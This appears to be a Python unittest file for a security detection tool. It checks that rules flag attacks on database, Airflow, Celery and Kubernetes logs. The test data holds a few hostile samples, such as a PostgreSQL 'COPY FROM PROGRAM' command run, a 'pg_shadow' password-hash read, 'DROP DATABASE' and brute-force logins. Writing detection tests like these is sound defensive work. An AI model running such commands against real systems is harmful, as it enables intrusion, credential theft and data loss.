    "Airflow Example Job That Runs Commands Started Through the Open API": ([web("/api/experimental/dags/example_trigger_target_dag/dag_runs")], [web("/api/experimental/dags/example_trigger_target_dag/dag_runs", status="403"), web("/api/v1/dags/x/dagRuns")]),
    "Airflow Job Started From the Internet Through the Old Open API": ([web("/api/experimental/dags/load/dag_runs")], [web("/api/experimental/dags/load/dag_runs", INSIDE), web("/api/experimental/dags/load/dag_runs", method="GET")]),
    "Celery Task Started or Worker Stopped From the Internet": ([web("/api/task/async-apply/tasks.run"), web("/flower/api/worker/shutdown/celery@w1")], [web("/api/task/async-apply/tasks.run", INSIDE), web("/api/tasks/apply"), web("/api/task/apply/x", status="401")]),
    "Workflow Server Told to Run a Job From the Internet": ([web("/api/deployments/0f8fad5b-d9cb-469f-a165-70867728950e/create_flow_run"), web("/api/v1/workflows/argo/submit")], [web("/api/deployments/filter"), web("/api/v1/workflows/argo", method="GET")]),
}


class Rules(unittest.TestCase):
    """Each rule, on its act and beside it"""
    @classmethod
    def setUpClass(cls):
        cls.old = S.RULE_DIRS
        S.RULE_DIRS = (S.CLOUD_BUNDLED,)
        cls.loaded = S.load()

    @classmethod
    def tearDownClass(cls):
        S.RULE_DIRS = cls.old

    def rows(self, *rows):
        return X._read_piece("c", "r", "\n".join(map(json.dumps, rows)) + "\n", lambda *a, **k: None, use_model=False)[0]

    def found(self, *rows):
        """{title: severity} of what the rules say; the behaviour rules too"""
        out = {}
        for r in self.rows(*rows):
            for t in r["n"].get("detected_by") or ():
                out[t.split(": ", 1)[-1]] = r["n"]["severity"] if r["n"].get("rule") == t.split(": ", 1)[-1] else "with " + r["n"].get("rule", "")
        return out

    def test_every_rule_has_its_two_examples_and_loads(self):
        self.assertEqual(set(self.loaded["skipped"]), {"below level"}, "only the events that a correlation counts")
        self.assertEqual({r["title"] for r in (*self.loaded["rules"], *self.loaded["correlations"])}, set(RULES) | set(test_chain_rules.RULES))

    def test_each_rule_fires_on_its_act_only(self):
        counted = {c["title"] for c in self.loaded["correlations"]}
        for title, (hits, quiet) in RULES.items():
            for rows in [hits] if title in counted else [[r] for r in hits]:
                with self.subTest(title, row=str(rows[0])[:250]):
                    self.assertIn(title, self.found(*rows))
            with self.subTest(title + ": ordinary"):
                self.assertNotIn(title, self.found(*quiet))


def of_line(line):
    return lib._db_facts({"text": line})


class Reading(unittest.TestCase):
    """The same line in the forms that servers and clouds write"""
    WHO = {"intact.db": "postgresql", "intact.db_user": "bob", "intact.db_client": OUTSIDE, "intact.db_from": "internet"}

    def test_the_forms_of_a_postgresql_line(self):
        said = "permission denied for table x"
        for name, line in {
                "Google": f"2026-01-01 18:00:21.083 UTC [77]: [1-1] db=shop,user=bob,host={OUTSIDE} ERROR:  {said}", "RDS": f"2026-01-01 18:00:21 UTC:{OUTSIDE}(5123):bob@shop:[77]:ERROR:  {said}",
                "Azure": f"2026-01-01 18:00:21 UTC-68a1b2c3.5f-user=bob,db=shop,client={OUTSIDE} ERROR:  {said}", "%h %u@%d": f"2026-01-01 18:00:21.083 UTC [77] {OUTSIDE}(5123) bob@shop ERROR:  {said}",
                "syslog": f"Jan  1 18:00:21 db1 postgres[77]: [3-1] user=bob,db=shop,app=psql,client={OUTSIDE} ERROR:  {said}"}.items():
            with self.subTest(name):
                got = of_line(line)
                self.assertEqual({k: got.get(k) for k in self.WHO}, self.WHO)
                self.assertEqual((got["intact.db_name"], got["intact.db_says"], got["intact.db_level"]), ("shop", said, "error"))

    def test_the_csv_the_json_and_the_audit_entry(self):
        csv = f'2026-01-01 18:00:21.083 UTC,"bob","shop",77,"{OUTSIDE}:5000",68a1b2c3.5f,3,"SELECT",2026-01-01 17:00:00 UTC,3/12,0,ERROR,42501,"permission denied for table x",,,,,,"select * from x",15,,"psql","client backend",,0'
        _, rows, _ = X.read(csv + "\n" + csv)
        js = {"timestamp": "2026-01-01 18:00:21.083 UTC", "user": "bob", "dbname": "shop", "pid": 77, "remote_host": OUTSIDE, "remote_port": 5000, "error_severity": "ERROR", "state_code": "42501",
              "message": "permission denied for table x", "statement": "select * from x", "application_name": "psql"}
        for row in (rows[0], js):
            got = X.sigma_event(row)
            self.assertEqual({k: got.get(k) for k in self.WHO}, self.WHO)
            self.assertEqual((got["intact.sql"], got["intact.db_says"], got["intact.db_app"]), ("select * from x", "permission denied for table x", "psql"))
        row = {"logName": "projects/p/logs/cloudaudit.googleapis.com%2Fdata_access", "protoPayload": {"serviceName": "cloudsql.googleapis.com", "methodName": "cloudsql.instances.query", "request": {
            "@type": "type.googleapis.com/google.cloud.sql.audit.v1.PgAuditEntry", "auditClass": "READ", "command": "SELECT", "statement": "SELECT * FROM  pg_shadow", "user": "bob", "database": "shop"}}}
        got = X.sigma_event(X._flat(row))
        self.assertEqual((got["intact.cloud"], got["intact.db"], got["intact.db_user"], got["intact.sql"]), ("gcp", "postgresql", "bob", "select * from pg_shadow"))
        row["protoPayload"]["request"] = {"@type": "type.googleapis.com/google.cloud.sql.audit.v1.MysqlAuditEntry", "query": "DROP DATABASE shop", "queryId": "1", "user": "bob", "ip": OUTSIDE}
        got = X.sigma_event(X._flat(row))
        self.assertEqual([got.get("intact." + k) for k in ("db", "db_user", "db_client", "sql")], ["mysql", "bob", OUTSIDE, "drop database shop"])
        got = of_line(f'2026-01-01 18:00:21.083 UTC [1]: [1-1] db=shop,user=bob,host={OUTSIDE} LOG:  AUDIT: SESSION,1,1,ROLE,CREATE ROLE,,,"create role ""x"" superuser, login",<not logged>')
        self.assertEqual(got["intact.sql"], 'create role "x" superuser, login')

    def test_the_other_servers(self):
        for line, want in {
                "2026-01-01T18:00:21.083123Z 12 [Note] [MY-010926] [Server] Access denied for user 'root'@'203.0.113.5' (using password: YES)": ("mysql", "login-failed", "root", OUTSIDE),
                "1767290421123456,host,root,203.0.113.5,12,0,FAILED_CONNECT,,,1045": ("mysql", "login-failed", "root", OUTSIDE),
                "2026-01-01 18:00:21.08 Logon       Login failed for user 'root'. Reason: Password did not match that for the login provided. [CLIENT: 203.0.113.5]": ("sqlserver", "login-failed", "root", OUTSIDE)}.items():
            got = of_line(line)
            self.assertEqual(tuple(got.get("intact." + k) for k in ("db", "db_event", "db_user", "db_client")), want)
        got = lib._db_facts(X._flat(mongo("Authentication failed", c="ACCESS", principalName="root", remote=OUTSIDE + ":5", error="UserNotFound")))
        self.assertEqual((got["intact.db"], got["intact.db_event"], got["intact.db_user"], got["intact.db_client"]), ("mongodb", "login-failed", "root", OUTSIDE))

    def test_a_line_of_another_program_is_no_database(self):
        for line in ("2026-01-01 18:00:21 ERROR: could not open file", "ERROR:  something", "INFO:     10.0.0.1:5000 - \"GET / HTTP/1.1\" 200 OK", "2026-01-01 18:00:21,083 ERROR [main] a.B - failed", "[Note] hello"):
            self.assertEqual(of_line(line), {}, line)
        self.assertEqual(lib._db_facts({"message": "user bob signed in", "user": "bob"}), {})

    def test_a_word_in_a_value_is_not_a_command(self):
        got = of_line("2026-01-01 18:00:21.083 UTC [77]: [1-1] db=shop,user=bob,host=10.0.0.1 LOG:  statement: INSERT  INTO a /* note */ VALUES ('it''s; DROP TABLE x')")
        self.assertEqual({k: v for k, v in got.items() if k.startswith("intact.sql")}, {"intact.sql": "insert into a values ('it''s; drop table x')", "intact.sql_code": "insert into a values ('?')"})


class SignIns(Rules):
    """The sign-in counters read a database's log, whole file too"""
    test_every_rule_has_its_two_examples_and_loads = test_each_rule_fires_on_its_act_only = None

    def fail_at(self, i, user, host=OUTSIDE):
        return pg(f'password authentication failed for user "{user}"', "FATAL", user, at=i, host=host)

    def test_brute_force_and_spray(self):
        got = self.found(*many(12, lambda i: self.fail_at(i, "postgres")), login("postgres", host=OUTSIDE, at=20))
        self.assertEqual(got["brute-force"], "with Brute force then success")
        self.assertIn("password-spray", self.found(*many(12, lambda i: self.fail_at(i, f"u{i}"))))

    def test_a_plain_file_too(self):
        lines = [self.fail_at(i, "postgres")["textPayload"] for i in range(12)]
        rows, st = X._read_piece("c", "r", "\n".join(lines) + "\n", lambda *a, **k: None, use_model=False)
        self.assertEqual(st["format"], "postgresql-log")
        self.assertTrue(any(r["n"].get("rule") == "Brute force" and r["n"]["src_ip"] == OUTSIDE for r in rows))

    def test_a_syslog_file_too(self):
        lines = [f'Jan  1 18:00:{i:02d} db1 postgres[{70 + i}]: [3-1] user=postgres,db=shop,app=[unknown],client={OUTSIDE} FATAL:  password authentication failed for user "postgres"' for i in range(12)]
        lines.append(f"Jan  1 18:01:00 db1 postgres[99]: [3-1] user=postgres,db=shop,app=psql,client={OUTSIDE} LOG:  statement: COPY t FROM PROGRAM 'id'")
        rows, _ = X._read_piece("c", "r", "\n".join(lines) + "\n", lambda *a, **k: None, use_model=False)
        rules = {r["n"].get("rule") for r in rows}
        self.assertIn("PostgreSQL Ran a Command of the Operating System", rules)
        self.assertTrue(any(r["n"].get("rule") == "Brute force" and r["n"]["src_ip"] == OUTSIDE for r in rows), rules)

    def test_errors_are_no_failed_sign_ins(self):
        rows = many(30, lambda i: error(f'invalid input syntax for "auth_user" password {i % 2}', at=i, host=OUTSIDE))
        self.assertNotIn("brute-force", self.found(*rows))

    def test_a_day_of_an_application_is_quiet(self):
        """Pools, migrations, monitoring, a backup and the vendor's agent: nothing above low."""
        rows = [login(at=1), login("postgres", at=2), login("backup", "pg_dump", at=3), pg("checkpoint starting: time", user="", db="", host="", at=4), pg("duration: 1022.3 ms  statement: select * from orders where 1=1 and id = 5", at=5),
                pg("automatic vacuum of table \"shop.public.orders\": index scans: 1", at=6), error('duplicate key value violates unique constraint "orders_pkey"', at=7), pg("INSERT INTO orders VALUES ('x')", "STATEMENT", at=8),
                error("canceling statement due to statement timeout", at=9), pg("could not receive data from client: Connection reset by peer", at=10), sql("CREATE TABLE IF NOT EXISTS public.jobs (id int)", at=11), sql("ALTER TABLE jobs ADD COLUMN a int", at=12),
                sql("CREATE EXTENSION IF NOT EXISTS pgcrypto", at=13), sql("GRANT SELECT ON ALL TABLES IN SCHEMA public TO reader", at=14), sql("select pg_read_file('x')", user="cloudsqladmin", host="[local]", at=15), sql("CREATE ROLE reader LOGIN PASSWORD 'x'", at=16),
                pg("disconnection: session time: 0:00:01.2 user=app database=shop host=10.4.0.7", at=17), *many(25, lambda i: error('relation "alembic_version" does not exist', at=20 + i)), my("SELECT /*!40001 SQL_NO_CACHE */ * FROM `orders`"), my("SET NAMES utf8mb4")]
        got = [(r["n"]["rule"], r["n"]["severity"]) for r in self.rows(*rows) if r["n"].get("severity") in ("medium", "high", "critical")]
        self.assertEqual(got, [])


class Sessions(Rules):
    """kubectl exec: a script opens thousands. One finding for each person and workload, with a count."""
    test_every_rule_has_its_two_examples_and_loads = test_each_rule_fires_on_its_act_only = None

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        folder = os.path.join(S.SIGMAHQ, "rules", "application", "kubernetes")
        if not os.path.isdir(folder):
            super().tearDownClass()
            raise unittest.SkipTest("SigmaHQ's rules are not here")
        S.RULE_DIRS = (S.GCP_BUNDLED, S.CLOUD_BUNDLED, folder)

    def shell(self, n, who="bob@example.org", pod="web-7d9c5b8f6d-x2x4z", ip=OUTSIDE, day=1, sub="exec"):
        """A session's two rows: its start and its end"""
        out = []
        for part in ("first", "last"):
            r = G.gke("create", f"core/v1/namespaces/shop/pods/{pod}/{sub}", who=who)
            r["protoPayload"]["requestMetadata"]["callerIp"] = ip
            r.update(timestamp=f"2026-12-{day:02d}T{n // 60 % 24:02d}:{n % 60:02d}:{'00' if part == 'first' else '40'}Z", operation={"id": f"{who}-{day}-{n}", part: True})
            out.append(r)
        return out

    def findings(self, rows):
        from services.fusion.mappers import map_external
        ents, _ = map_external({"External.cloud": self.rows(*rows)}, run_id="r", data_type="cloud", label="x")
        return sorted((e.attrs["title"].split(": ", 1)[1], e.attrs["occurrences"], e.severity, e.attrs.get("message")) for e in ents if e.type == "event")

    def test_one_finding_for_each_person_and_workload(self):
        rows = [r for d in (1, 5, 9) for n in range(100) for r in self.shell(n, day=d, pod=f"web-7d9c5b8f6d-x2x4{'zbc'[n % 3]}")] + self.shell(1, "eve@example.org") + self.shell(2, pod="db-0")
        got = self.findings(rows)
        self.assertEqual([(t.split(" (", 1)[1], n, s) for t, n, s, _ in got], [("bob@example.org in shop/db)", 1, "medium"), ("bob@example.org in shop/web)", 300, "medium"), ("eve@example.org in shop/web)", 1, "medium")])
        self.assertEqual(got[1][3], f"300 session(s) of bob@example.org in shop/web. Addresses: {OUTSIDE} x300")

    def test_a_new_address_is_a_finding_of_its_own(self):
        rows = [r for d in (1, 5, 9) for n in range(10) for r in self.shell(n, day=d)]
        got = self.findings(rows + self.shell(700, day=9, ip="198.51.100.77"))
        self.assertEqual([(t.split(" (", 1)[1], n) for t, n, _, _ in got], [("bob@example.org in shop/web)", 30), ("bob@example.org in shop/web, new address 198.51.100.77)", 1)])
        self.assertEqual(len(self.findings(rows[:20] + self.shell(700, day=1, ip="198.51.100.77"))), 1, "a person who is not known yet")
        self.assertEqual(len(self.findings([r for d in range(1, 10) for n in range(9) for r in self.shell(n, day=d, ip=f"198.51.100.{d}")])), 1, "a person whose address changes each day")

    def test_the_same_in_the_clusters_own_log(self):
        rows = [G.as_audit(r) for n in range(5) for r in self.shell(n)]
        for i, r in enumerate(rows):
            r["auditID"] = f"a{i // 2}"
        self.assertEqual([x[1] for x in self.findings(rows)], [5])

    def test_a_new_person_is_not_lost_in_a_count(self):
        """Up to three people: a finding each. More: one finding that names them."""
        for others, want in (([], 2), (["ann", "carl"], 1)):
            who = lambda i: ("eve" if i == 9 else others[i] if i < len(others) else "bob") + "@example.org"      # noqa: E731, B023
            rows = [G.gke("create", f"core/v1/namespaces/shop/pods/p{i}", G.pod(G.PRIV), at=i, who=who(i)) for i in range(10)]
            got = [(n, m) for t, n, _, m in self.findings(rows) if t == "Kubernetes Privileged Pod Deployed"]
            self.assertEqual(len(got), want, got)
            if want == 1:
                self.assertIn("Accounts: bob@example.org x7", got[0][1])
                self.assertIn("eve@example.org x1", got[0][1])
            else:
                self.assertEqual(sorted(n for n, _ in got), [1, 9])

    def test_the_platforms_and_the_internets_noise_is_context(self):
        kube = "system:serviceaccount:kube-system:cronjob-controller"
        rows = [G.gke("create", "batch/v1/namespaces/kube-system/jobs/j-29", G.template(G.pod(G.PRIV)), who=kube), G.gke("create", "core/v1/namespaces/kube-system/pods/j-29-x2x4z", G.pod(G.PRIV), who="system:serviceaccount:kube-system:job-controller"),
                G.iam("editor", "serviceAccount:1234@cloudservices.gserviceaccount.com"), G.iam("container.serviceAgent", "serviceAccount:service-1234@container-engine-robot.iam.gserviceaccount.com"),
                *many(60, lambda i: G.gke("list", f"core/v1/namespaces/n{i}/{'pods' if i % 2 else 'secrets'}", who="system:anonymous", code=7, allow=False, at=i)),
                *many(12, lambda i: G.gke("get", f"apps/v1/namespaces/n/k{i}/x", who="system:anonymous", code=7, allow=False, at=i)),
                event("Pulling", 'Pulling image "nginx:1.27"'), event("BackOff", "Back-off restarting failed container web"), event("Killing", "Stopping container web"), event("Scheduled", "Successfully assigned shop/web to n1")]
        self.assertEqual([x[:3] for x in self.findings(rows)], [])
        self.assertTrue(any("low" == r["n"].get("severity") for r in self.rows(*rows)), "lowered, not hidden")


class Written(unittest.TestCase):
    def test_the_rules_are_generic_and_say_their_source(self):
        for f in os.listdir(S.CLOUD_BUNDLED):
            with open(os.path.join(S.CLOUD_BUNDLED, f), encoding="utf-8") as h:
                docs = list(yaml.safe_load_all(h))
            self.assertEqual(len({d["id"] for d in docs}), len(docs))
            for d in docs:
                if d.get("level") == "informational":      # one link of a chain, no finding of its own
                    continue
                self.assertTrue(d["references"] and d["falsepositives"] and d["description"], d["title"])
                self.assertFalse(re.search(r"sqlmap|metasploit|(?<![\w.])\d{10,}", json.dumps(d.get("detection") or {})), d["title"])


if __name__ == "__main__":
    unittest.main()
